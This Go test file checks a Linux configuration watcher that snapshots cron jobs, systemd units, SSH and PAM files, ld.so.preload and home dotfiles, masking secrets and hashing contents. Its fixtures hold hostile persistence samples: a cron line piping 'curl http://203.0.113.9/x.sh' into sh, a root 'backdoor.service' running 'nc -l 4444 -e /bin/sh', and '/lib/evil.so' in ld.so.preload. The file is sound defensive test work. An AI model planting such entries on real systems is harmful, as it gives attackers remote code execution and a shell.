package watch

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// machine builds a directory that stands for a Linux machine's "/".
type machine struct {
	t    *testing.T
	root string
}

func newMachine(t *testing.T) machine { return machine{t: t, root: t.TempDir()} }

func (m machine) write(path, content string) {
	m.t.Helper()
	full := filepath.Join(m.root, filepath.FromSlash(path))
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		m.t.Fatal(err)
	}
	if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
		m.t.Fatal(err)
	}
}

func (m machine) link(path, target string) {
	m.t.Helper()
	full := filepath.Join(m.root, filepath.FromSlash(path))
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		m.t.Fatal(err)
	}
	if err := os.Symlink(target, full); err != nil {
		m.t.Skip("symlinks are not available here")
	}
}

func (m machine) mkdir(path string) {
	m.t.Helper()
	if err := os.MkdirAll(filepath.Join(m.root, filepath.FromSlash(path)), 0o755); err != nil {
		m.t.Fatal(err)
	}
}

func find(t *testing.T, s Snapshot, kind, key string) Entry {
	t.Helper()
	for _, entry := range s.Entries {
		if entry.Kind == kind && entry.Key == key {
			return entry
		}
	}
	t.Fatalf("no %s %q in %v", kind, key, keys(s))
	return Entry{}
}

func has(s Snapshot, kind, key string) bool {
	for _, entry := range s.Entries {
		if entry.Kind == kind && entry.Key == key {
			return true
		}
	}
	return false
}

func keys(s Snapshot) []string {
	var out []string
	for _, entry := range s.Entries {
		out = append(out, entry.Kind+" "+entry.Key)
	}
	return out
}

func TestLinuxListsTheFilesThatMatterWithoutTheirContent(t *testing.T) {
	m := newMachine(t)
	m.write("/etc/ssh/sshd_config", "PermitRootLogin no\n")
	m.write("/etc/ssh/sshd_config.d/10-local.conf", "PasswordAuthentication no\n")
	m.write("/etc/hosts", "127.0.0.1 localhost\n")
	m.write("/etc/ld.so.preload", "/lib/evil.so\n")
	m.write("/etc/pam.d/sshd", "auth required pam_unix.so\n")
	m.write("/etc/motd", "not watched\n")
	s := CollectLinux(m.root)
	if !s.Complete {
		t.Fatalf("a normal machine gave an incomplete list: %v", s.Problems)
	}
	for _, want := range []string{"/etc/ssh/sshd_config", "/etc/ssh/sshd_config.d/10-local.conf", "/etc/hosts", "/etc/ld.so.preload", "/etc/pam.d/sshd"} {
		if entry := find(t, s, KindFile, want); entry.Hash == "" {
			t.Errorf("%s has no hash", want)
		}
	}
	if has(s, KindFile, "/etc/motd") {
		t.Error("a file that is not on the list was watched")
	}
	data, _, _ := Encode(s)
	if strings.Contains(string(data), "evil.so") || strings.Contains(string(data), "PermitRootLogin") {
		t.Fatal("the content of a file is in the snapshot")
	}
	// An edit changes the hash of that file and nothing else.
	before := find(t, s, KindFile, "/etc/ssh/sshd_config").Hash
	other := find(t, s, KindFile, "/etc/hosts").Hash
	m.write("/etc/ssh/sshd_config", "PermitRootLogin yes\n")
	after := CollectLinux(m.root)
	if find(t, after, KindFile, "/etc/ssh/sshd_config").Hash == before {
		t.Error("an edited sshd_config kept its hash")
	}
	if find(t, after, KindFile, "/etc/hosts").Hash != other {
		t.Error("an untouched file changed its hash")
	}
}

func TestLinuxListsCronJobsWithTheirCommandMasked(t *testing.T) {
	m := newMachine(t)
	m.write("/etc/crontab", "# m h dom mon dow user command\nSHELL=/bin/sh\nPATH=/usr/bin\n17 * * * * root cd / && run-parts /etc/cron.hourly\n")
	m.write("/etc/cron.d/backup", "0 3 * * * backup /usr/bin/backup --password hunter2 /data\n")
	m.write("/etc/cron.daily/logrotate", "#!/bin/sh\nlogrotate /etc/logrotate.conf\n")
	m.write("/var/spool/cron/crontabs/bob", "* * * * * curl http://203.0.113.9/x.sh | sh\n")
	m.write("/var/spool/cron/atjobs/a0001", "echo hi\n")
	s := CollectLinux(m.root)
	crontab := find(t, s, KindScheduled, "cron:/etc/crontab")
	if strings.Contains(crontab.Detail, "SHELL=") || strings.Contains(crontab.Detail, "# m h") || !strings.Contains(crontab.Detail, "run-parts") {
		t.Errorf("a crontab shows its lines without comments and variables: %q", crontab.Detail)
	}
	data, _, _ := Encode(s)
	if strings.Contains(string(data), "hunter2") {
		t.Fatal("a password in a cron job is in the snapshot")
	}
	if backup := find(t, s, KindScheduled, "cron:/etc/cron.d/backup"); !strings.Contains(backup.Detail, "***") {
		t.Errorf("the password was not masked: %q", backup.Detail)
	}
	if user := find(t, s, KindScheduled, "cron:/var/spool/cron/crontabs/bob"); !strings.Contains(user.Detail, "203.0.113.9") {
		t.Errorf("what a user's job runs must be readable: %q", user.Detail)
	}
	find(t, s, KindScheduled, "/etc/cron.daily/logrotate")
	find(t, s, KindScheduled, "/var/spool/cron/atjobs/a0001")
}

func TestLinuxListsOwnUnitsDropinsAndWhatIsEnabledButNotEveryVendorUnit(t *testing.T) {
	m := newMachine(t)
	m.write("/lib/systemd/system/ssh.service", "[Service]\nExecStart=/usr/sbin/sshd -D\n")
	m.write("/lib/systemd/system/cron.service", "[Service]\nExecStart=/usr/sbin/cron -f\n")
	m.write("/etc/systemd/system/backdoor.service", "[Unit]\nDescription=x\n[Service]\nExecStart=/usr/bin/nc -l 4444 -e /bin/sh\nUser=root\n")
	m.write("/etc/systemd/system/cleanup.timer", "[Timer]\nOnCalendar=daily\n")
	m.write("/etc/systemd/system/ssh.service.d/override.conf", "[Service]\nExecStartPre=/tmp/x\n")
	m.link("/etc/systemd/system/multi-user.target.wants/ssh.service", "/lib/systemd/system/ssh.service")
	m.link("/etc/systemd/system/multi-user.target.wants/backdoor.service", "/etc/systemd/system/backdoor.service")
	m.link("/etc/systemd/system/timers.target.wants/cleanup.timer", "/etc/systemd/system/cleanup.timer")
	m.link("/etc/systemd/system/apt-daily.service", "/dev/null")
	s := CollectLinux(m.root)

	backdoor := find(t, s, KindService, "systemd:backdoor.service")
	if !strings.Contains(backdoor.Detail, "nc -l 4444") || !strings.Contains(backdoor.Detail, "User=root") {
		t.Errorf("a new unit must show what it runs: %q", backdoor.Detail)
	}
	find(t, s, KindScheduled, "systemd:cleanup.timer")
	find(t, s, KindService, "systemd-dropin:/etc/systemd/system/ssh.service.d/override.conf")
	enabled := find(t, s, KindService, "systemd-enabled:/etc/systemd/system/multi-user.target.wants/ssh.service")
	before := enabled.Hash
	find(t, s, KindService, "systemd-enabled:/etc/systemd/system/multi-user.target.wants/backdoor.service")
	find(t, s, KindScheduled, "systemd-enabled:/etc/systemd/system/timers.target.wants/cleanup.timer")
	if has(s, KindService, "systemd:apt-daily.service") {
		t.Error("a masked unit was listed as a unit")
	}
	if has(s, KindService, "systemd:cron.service") || has(s, KindService, "systemd:ssh.service") {
		t.Error("a unit that is only in the package directory was listed on its own")
	}
	// A package update changes the vendor unit's file: the enabled entry must not change with it.
	m.write("/lib/systemd/system/ssh.service", "[Service]\nExecStart=/usr/sbin/sshd -D -e\n")
	if find(t, CollectLinux(m.root), KindService, "systemd-enabled:/etc/systemd/system/multi-user.target.wants/ssh.service").Hash != before {
		t.Error("a package update of a vendor unit changed what is enabled")
	}
}

func TestLinuxReadsTheHomesOfAccountsThatCanSignInAndNoOthers(t *testing.T) {
	m := newMachine(t)
	m.write("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:d:/usr/sbin:/usr/sbin/nologin\nbob:x:1000:1000:b:/home/bob:/bin/bash\nsvc:x:998:998:s:/var/svc:/bin/false\n")
	m.write("/root/.bashrc", "# root\n")
	m.write("/home/bob/.bashrc", "alias ls='ls -l'\n")
	m.write("/home/bob/.profile", "x\n")
	m.write("/home/bob/.config/autostart/updater.desktop", "[Desktop Entry]\nName=Updater\nExec=/home/bob/.cache/upd --token abc123\n")
	m.write("/home/bob/.config/systemd/user/sync.service", "[Service]\nExecStart=/home/bob/sync\n")
	m.write("/var/svc/.bashrc", "# a service account's file is not watched\n")
	s := CollectLinux(m.root)
	find(t, s, KindFile, "/root/.bashrc")
	find(t, s, KindFile, "/home/bob/.bashrc")
	find(t, s, KindFile, "/home/bob/.profile")
	auto := find(t, s, KindAutostart, "/home/bob/.config/autostart/updater.desktop")
	if !strings.Contains(auto.Detail, "upd") || strings.Contains(auto.Detail, "abc123") {
		t.Errorf("the autostart command is shown with its secret masked: %q", auto.Detail)
	}
	find(t, s, KindService, "systemd-user:/home/bob/.config/systemd/user/sync.service")
	if has(s, KindFile, "/var/svc/.bashrc") {
		t.Error("a home of an account that cannot sign in was watched")
	}
	data, _, _ := Encode(s)
	if strings.Contains(string(data), `"bob"`) {
		t.Error("an account name is in the snapshot")
	}
}

func TestLinuxANewCronJobChangesTheSnapshotHashAndAnUnchangedMachineDoesNot(t *testing.T) {
	m := newMachine(t)
	m.write("/etc/crontab", "17 * * * * root run-parts /etc/cron.hourly\n")
	_, first, _ := Encode(CollectLinux(m.root))
	_, again, _ := Encode(CollectLinux(m.root))
	if first != again {
		t.Fatal("a machine that did not change gave another snapshot: every minute would send one")
	}
	m.write("/etc/cron.d/evil", "* * * * * root /tmp/x\n")
	_, changed, _ := Encode(CollectLinux(m.root))
	if changed == first {
		t.Fatal("a new cron job did not change the snapshot")
	}
}

func TestLinuxMissingTreeIsAnEmptyCompleteList(t *testing.T) {
	s := CollectLinux(t.TempDir())
	if !s.Complete || len(s.Entries) != 0 {
		t.Fatalf("a machine without any of the files must give an empty list: %+v", s)
	}
}
